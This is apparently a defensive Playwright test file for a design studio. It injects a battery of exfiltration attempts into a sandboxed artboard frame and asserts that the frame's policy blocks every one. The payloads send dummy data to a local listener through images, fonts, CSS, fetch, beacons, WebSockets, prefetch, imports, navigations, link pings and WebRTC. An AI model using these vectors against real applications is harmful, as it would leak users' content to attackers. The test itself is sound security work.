/**
 * Exfil battery: every channel a hostile artboard could use to send the
 * project's content out, fired at a real local listener that records each
 * request. The listener must hear nothing.
 *
 * Two listeners: plain HTTP and HTTPS with a throwaway self-signed cert
 * for 127.0.0.1 (minted here at startup, never committed). The HTTPS side
 * matters: the old frame policy allowed `img/font/media-src https:`, so
 * only an https listener can prove what left before the lockdown. A UDP
 * socket listens for STUN: WebRTC rides no CSP-governed transport, so the
 * battery measures it and the handoff names it as a residual channel.
 *
 * Vectors run as project code through the app's own pipeline (poison the
 * evil file, select it, its frame boots and fires). Navigating vectors get
 * one boot each: the first success destroys the document that fired it.
 */
import { execFileSync } from "node:child_process";
import { createSocket } from "node:dgram";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { createServer as createHttp } from "node:http";
import { createServer as createHttps } from "node:https";
import { tmpdir } from "node:os";
import path from "node:path";

import { chromium } from "playwright";
import type { Browser, Page } from "playwright";
import { afterAll, beforeAll, expect, test } from "vite-plus/test";

import { buildAndServe } from "./serve.ts";
import "./studio-probe.ts";

declare global {
  interface Window {
    __exfil?: {
      results?: Record<string, string>;
      violations?: string[];
    };
  }
}

/** Ports: exfil 5257, proof 5251, pictures 5253, canvas 5252, hostile 5254. */
const PORT = 5257;

const EVIL_ID = "pricing";
const EVIL_FILE = "pages/pricing.tsx";

interface Hit {
  readonly body: string;
  readonly url: string;
}

/** Every request and every TCP connect the listeners saw, in order. */
const hits: Hit[] = [];
const connects: string[] = [];
const datagrams: string[] = [];

const note = (url: string, body: string): void => {
  hits.push({ body: body.slice(0, 200), url });
};

const root = path.join(import.meta.dirname, "..");
let browser: Browser | null = null;
let page: Page;
let app: { stop: () => void; url: string };
const problems: string[] = [];

let httpServer: ReturnType<typeof createHttp> | null = null;
let httpsServer: ReturnType<typeof createHttps> | null = null;
let udpSocket: ReturnType<typeof createSocket> | null = null;
let httpPort = 0;
let httpsPort = 0;
let udpPort = 0;

const answer = (
  request: { url?: string; method?: string },
  response: {
    end: (body?: string) => void;
    setHeader: (name: string, value: string) => void;
  },
  chunks: Buffer[],
  tag: string,
): void => {
  const url = `${tag}${request.url ?? "/"}`;

  if ((request.method ?? "GET") === "GET" || url.includes("/ws")) {
    note(url, "");
  } else {
    note(url, Buffer.concat(chunks).toString("utf-8"));
  }

  response.end("ok");
};

const later = (code: string): string => `window.setTimeout(() => { ${code} }, 3000);`;

const listen = async (): Promise<void> => {
  const dir = mkdtempSync(path.join(tmpdir(), "exfil-"));

  execFileSync("openssl", [
    "req",
    "-x509",
    "-newkey",
    "rsa:2048",
    "-keyout",
    path.join(dir, "key.pem"),
    "-out",
    path.join(dir, "cert.pem"),
    "-days",
    "2",
    "-nodes",
    "-subj",
    "/CN=127.0.0.1",
    "-addext",
    "subjectAltName=IP:127.0.0.1",
  ]);

  const key = readFileSync(path.join(dir, "key.pem"));
  const cert = readFileSync(path.join(dir, "cert.pem"));

  httpServer = createHttp((request, response) => {
    const chunks: Buffer[] = [];

    request.on("data", (chunk: Buffer) => chunks.push(chunk));
    request.on("end", () => {
      answer(
        request,
        {
          end: (body = "") => response.end(body),
          setHeader: (name, value) => response.setHeader(name, value),
        },
        chunks,
        "http:",
      );
    });
  });

  httpsServer = createHttps({ cert, key }, (request, response) => {
    response.setHeader("access-control-allow-origin", "*");
    const chunks: Buffer[] = [];

    request.on("data", (chunk: Buffer) => chunks.push(chunk));
    request.on("end", () => {
      answer(
        request,
        {
          end: (body = "") => response.end(body),
          setHeader: (name, value) => response.setHeader(name, value),
        },
        chunks,
        "https:",
      );
    });
  });

  udpSocket = createSocket("udp4");
  udpSocket.on("message", (message) => {
    datagrams.push(message.toString("utf-8", 0, 40));
  });

  const httpReady = Promise.withResolvers<undefined>();
  httpServer?.listen(0, "127.0.0.1", () => {
    // SAFETY: a bound TCP server reports an object address with its port.
    const address = httpServer?.address() as { port: number } | null | undefined;

    if (address) {
      httpPort = address.port;
    }

    httpReady.resolve(undefined);
  });

  const httpsReady = Promise.withResolvers<undefined>();
  httpsServer?.listen(0, "127.0.0.1", () => {
    // SAFETY: a bound TCP server reports an object address with its port.
    const address = httpsServer?.address() as { port: number } | null | undefined;

    if (address) {
      httpsPort = address.port;
    }

    httpsReady.resolve(undefined);
  });

  const udpReady = Promise.withResolvers<undefined>();
  udpSocket?.bind(0, "127.0.0.1", () => {
    // SAFETY: a bound UDP socket reports an object address with its port.
    const address = udpSocket?.address() as { port: number } | null | undefined;

    if (address) {
      udpPort = address.port;
    }

    udpReady.resolve(undefined);
  });

  await Promise.all([httpReady.promise, httpsReady.promise, udpReady.promise]);
};

beforeAll(async () => {
  await listen();
  app = await buildAndServe(root, PORT);
  browser = await chromium.launch({
    args: ["--enable-gpu", "--ignore-gpu-blocklist", "--use-angle=vulkan"],
    channel: "chromium",
  });
  page = await browser.newPage({
    ignoreHTTPSErrors: true,
    viewport: { height: 1080, width: 1920 },
  });
  page.on("pageerror", (error) => problems.push(error.message));
  await page.goto(app.url, { waitUntil: "load" });
  await page.waitForSelector("[data-studio]");
  await page.waitForFunction(
    () => window.__studio && [...window.__studio.hosts.keys()].length > 0,
    null,
    { timeout: 60_000 },
  );
}, 240_000);

afterAll(async () => {
  await browser?.close();
  browser = null;
  app?.stop();
  httpServer?.close();
  httpsServer?.close();
  udpSocket?.close();
});

const fresh = async (): Promise<void> => {
  await page.goto(app.url, { waitUntil: "load" });
  await page.waitForSelector("[data-studio]");
  await page.waitForFunction(
    () => window.__studio && [...window.__studio.hosts.keys()].length > 0,
    null,
    { timeout: 60_000 },
  );
};

/** Replace the evil artboard's file with `attack` plus its own source. */
const poison = (attack: string): Promise<boolean> =>
  page.evaluate(
    (args: { attack: string; file: string }) => {
      const studio = window.__studio;
      const before = String(studio.state().files.get(args.file));

      return studio.applyRemote({
        author: "exfil-test",
        base: studio.revision(),
        edits: [
          {
            end: before.length,
            file: args.file,
            insert: `${args.attack}\n${before}`,
            start: 0,
          },
        ],
        id: `exfil-${String(Date.now())}-${Math.random().toString(36).slice(2)}`,
      });
    },
    { attack, file: EVIL_FILE },
  );

const selectLive = async (id: string): Promise<void> => {
  await page.evaluate((target: string) => window.__studio.select(target), id);
  await page.waitForFunction((target: string) => window.__studio.hosts.has(target), id, {
    polling: 200,
    timeout: 60_000,
  });
};

const frameBody = (id: string) =>
  page.frameLocator(`[data-artboard="${id}"] iframe[title]`).locator("body");

const verdictsOf = (): Promise<Record<string, string>> =>
  frameBody(EVIL_ID).evaluate(() => window.__exfil?.results ?? {});

const clearHits = (): void => {
  hits.length = 0;
  connects.length = 0;
  datagrams.length = 0;
};

const httpBase = (): string => `http://127.0.0.1:${String(httpPort)}/x?`;
const httpsBase = (): string => `https://127.0.0.1:${String(httpsPort)}/x?`;

const httpsUrl = (vector: string): string => `${httpsBase()}v=${vector}&d=EXFILDATA`;

/**
 * One boot's battery: every non-navigating vector, each tagging its URL
 * with its name. `results[v]` is `sent` when the load left (or the network
 * failed past the policy), `blocked` when the policy refused it.
 */
const battery = (): string => `
window.__exfil = { results: {}, violations: [] };
document.addEventListener("securitypolicyviolation", (event) => {
  window.__exfil.violations.push(event.violatedDirective + "|" + event.blockedURI);
});
(async () => {
  const out = window.__exfil.results;
  // Rejections land before their violation event, so a verdict read in the
  // catch misreads the race. Runs report the network outcome; the verdict
  // is decided after the settle below, when violations have arrived.
  const seen = (v) => window.__exfil.violations.some((hit) => hit.includes("v=" + v + "&"));
  const settle = (v, net) => {
    out[v] = seen(v) ? "blocked" : (net ? "sent" : "attempted");
  };
  const fire = async (v, run) => {
    let net = false;
    try { net = await run(); } catch { net = false; }
    await new Promise((resolve) => window.setTimeout(resolve, 350));
    settle(v, net);
  };
  const HTTP = ${JSON.stringify(httpBase())};
  const HTTPS = ${JSON.stringify(httpsBase())};
  const img = (v, base) => fire(v, () => new Promise((resolve) => {
    const el = new Image();
    el.onload = () => resolve(true);
    el.onerror = () => resolve(false);
    el.src = base + "v=" + v + "&d=EXFILDATA";
  }));
  await img("image-http", HTTP);
  await img("image-https", HTTPS);
  await fire("font-https", async () => {
    await new FontFace("exfil", "url(" + HTTPS + "v=font-https&d=EXFILDATA)").load();
    return true;
  });
  await fire("media-https", async () => {
    const el = document.createElement("video");
    el.src = HTTPS + "v=media-https&d=EXFILDATA";
    document.body.append(el);
  });
  await fire("css-url-https", async () => {
    const el = document.createElement("div");
    el.style.backgroundImage = "url(" + HTTPS + "v=css-url-https&d=EXFILDATA)";
    document.body.append(el);
  });
  await fire("css-import-https", async () => {
    const el = document.createElement("style");
    el.textContent = "@import url(" + HTTPS + "v=css-import-https&d=EXFILDATA);";
    document.head.append(el);
  });
  await fire("fetch-https", async () => {
    await fetch(HTTPS + "v=fetch-https&d=EXFILDATA", { body: "EXFILDATA", method: "POST" });
    return true;
  });
  await fire("fetch-http", async () => {
    await fetch(HTTP + "v=fetch-http&d=EXFILDATA");
    return true;
  });
  await fire("beacon-https", async () => {
    return navigator.sendBeacon(HTTPS + "v=beacon-https&d=EXFILDATA", "EXFILDATA");
  });
  await fire("ws", async () => new Promise((resolve) => {
    try {
      const socket = new WebSocket("ws://127.0.0.1:${String(httpPort)}/ws?v=ws&d=EXFILDATA");
      socket.onerror = () => resolve(false);
      socket.onopen = () => { socket.close(); resolve(true); };
    } catch { resolve(false); }
  }));
  await fire("eventsource", async () => {
      try {
        const source = new EventSource(HTTP + "v=eventsource&d=EXFILDATA");
        source.onerror = () => source.close();
      } catch { /* constructor throws are caught by fire */ }
  });
  await fire("prefetch", async () => {
    const el = document.createElement("link");
    el.rel = "prefetch";
    el.href = HTTPS + "v=prefetch&d=EXFILDATA";
    document.head.append(el);
  });
  await fire("preconnect", async () => {
    const el = document.createElement("link");
    el.rel = "preconnect";
    el.href = "https://127.0.0.1:${String(httpsPort)}";
    document.head.append(el);
  });
  // A preconnect URL is an origin, so it carries no vector tag: match the
  // directive instead. When Chrome fires none, the verdict below keeps the
  // settle's answer and the handoff names the residual.
  if (out["preconnect"] !== "blocked" && window.__exfil.violations.some((hit) => hit.startsWith("connect-src|"))) {
    out["preconnect"] = "blocked";
  }
  await fire("import-https", async () => {
    await import(HTTPS + "v=import-https&d=EXFILDATA");
    return true;
  });
  await fire("stylesheet-https", async () => {
    const el = document.createElement("link");
    el.rel = "stylesheet";
    el.href = HTTPS + "v=stylesheet-https&d=EXFILDATA";
    document.head.append(el);
  });
  try {
    const opened = window.open(HTTPS + "v=popup&d=EXFILDATA", "_blank");
    out["popup"] = opened === null ? "blocked" : "opened";
  } catch { out["popup"] = "blocked"; }
  try {
    const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${String(udpPort)}" }] });
    peer.createDataChannel("exfil");
    const offer = await peer.createOffer();
    await peer.setLocalDescription(offer);
    await new Promise((resolve) => window.setTimeout(resolve, 1500));
    out["webrtc"] = "gathered";
    peer.close();
  } catch { out["webrtc"] = "unsupported"; }
  out["done"] = "yes";
})();
`;

test("no resource load, fetch or socket leaves the frame", async () => {
  await fresh();
  clearHits();
  expect(await poison(battery())).toBe(true);
  await selectLive(EVIL_ID);
  await expect
    .poll(() => verdictsOf().then((results) => results["done"] ?? "no"), {
      timeout: 90_000,
    })
    .toBe("yes");
  // Let late requests (beacons, STUN retries) land, then read the verdicts.
  await page.waitForTimeout(2500);

  const results = await verdictsOf();

  const violations = await frameBody(EVIL_ID).evaluate(() => window.__exfil?.violations ?? []);

  const heard = hits.map((hit) => hit.url);

  writeFileSync(
    `${tmpdir()}/exfil-results.json`,
    JSON.stringify({ datagrams, heard, results, violations }, null, 2),
  );

  // The listener hears nothing: no image, font, media, stylesheet, fetch,
  // beacon, socket or prefetch request, over http or https.
  expect(heard).toEqual([]);

  // Every vector reports the policy refusing it, except the popup (the
  // sandbox refuses it) and WebRTC (measured below, named as residual).
  for (const vector of [
    "image-http",
    "image-https",
    "font-https",
    "media-https",
    "css-url-https",
    "css-import-https",
    "fetch-https",
    "fetch-http",
    "beacon-https",
    "ws",
    "eventsource",
    "prefetch",
    "preconnect",
    "import-https",
    "stylesheet-https",
  ]) {
    expect(results[vector]).toBe("blocked");
  }

  expect(results["popup"]).toBe("blocked");
}, 180_000);

test("no top or self navigation leaves the frame either", async () => {
  // Each navigation fires three seconds after the frame boots, past the
  // load the host awaits: a refused navigation leaves the stage standing,
  // while one that got through replaces the document the stage checks.
  const navigations = {
    assign: later(`location.assign(${JSON.stringify(httpsUrl("nav-assign"))});`),
    replace: later(`location.replace(${JSON.stringify(httpsUrl("nav-replace"))});`),
    meta: later(
      `document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=${httpsUrl("nav-meta")}">');`,
    ),
    form: later(
      `const form = document.createElement("form"); form.method = "POST"; form.action = ${JSON.stringify(httpsUrl("nav-form"))}; const input = document.createElement("input"); input.name = "d"; input.value = "EXFILDATA"; form.append(input); document.body.append(form); form.submit();`,
    ),
    anchor: later(
      `const anchor = document.createElement("a"); anchor.href = ${JSON.stringify(httpsUrl("nav-anchor"))}; document.body.append(anchor); anchor.click();`,
    ),
  };

  /* oxlint-disable eslint/no-await-in-loop -- one boot per navigation: the navigation fires past the load, and only a success destroys the document. */
  for (const [name, code] of Object.entries(navigations)) {
    await fresh();
    clearHits();
    expect(await poison(code)).toBe(true);
    await selectLive(EVIL_ID);
    // The load the host awaits lands first; the navigation fires after.
    // A refused one leaves the stage standing with the editor untouched.
    await page.waitForTimeout(6000);

    // The frame document carries its runtime script; a navigation that got
    // through replaces the document with the listener's answer or an error
    // page, neither of which has it.
    const stage = await frameBody(EVIL_ID).evaluate(
      () => document.querySelector('script[src="/areia-frame.min.js"]') !== null,
    );

    const alive = await page.evaluate(
      (target: string) => window.__studio.hosts.has(target),
      EVIL_ID,
    );

    writeFileSync(
      `${tmpdir()}/exfil-nav-${name}.json`,
      JSON.stringify({ alive, heard: hits.map((hit) => hit.url), stage }, null, 2),
    );

    expect(
      hits.map((hit) => hit.url),
      `navigation ${name} reached the listener`,
    ).toEqual([]);
    expect(stage, `navigation ${name} replaced the frame`).toBe(true);
    expect(alive, `navigation ${name} killed the frame`).toBe(true);
    expect(page.url()).toBe(`${app.url}/`);
  }
  /* oxlint-enable eslint/no-await-in-loop */
}, 240_000);

test("a keyboard-activated link sends no hyperlink auditing ping", async () => {
  await fresh();
  clearHits();
  const fire = httpsUrl("ping-fire");
  const nav = httpsUrl("ping-nav");
  const inject = `window.setTimeout(() => { const anchor = document.createElement("a"); anchor.id = "ping-link"; anchor.href = ${JSON.stringify(nav)}; anchor.ping = ${JSON.stringify(fire)}; anchor.textContent = "follow for the pictures"; anchor.style.cssText = "position:fixed;left:8px;top:8px;z-index:999999;font-size:32px;"; document.body.append(anchor); }, 500);`;

  expect(await poison(inject)).toBe(true);
  await selectLive(EVIL_ID);
  const link = frameBody(EVIL_ID).locator("#ping-link");
  await link.waitFor({ timeout: 60_000 });

  // The frame strips the auditing attribute where it mounts and when it
  // is set later, so by activation time there is nothing to fire.
  await expect
    .poll(() => link.evaluate((element) => element.getAttribute("ping")), {
      timeout: 30_000,
    })
    .toBe(null);

  // A real user gesture: keyboard focus enters the frame, Enter activates.
  await link.focus();
  await page.keyboard.press("Enter");
  // A fired ping POSTs past the load: wait for it to land, like the
  // battery's late-request settle above. Fake timers cannot cross the
  // browser boundary, so this genuine delay stays.
  await page.waitForTimeout(3000);

  expect(
    hits.map((hit) => hit.url),
    "keyboard-activated link pinged the listener",
  ).toEqual([]);
}, 180_000);

test("the page never threw", () => {
  expect(problems).toEqual([]);
});
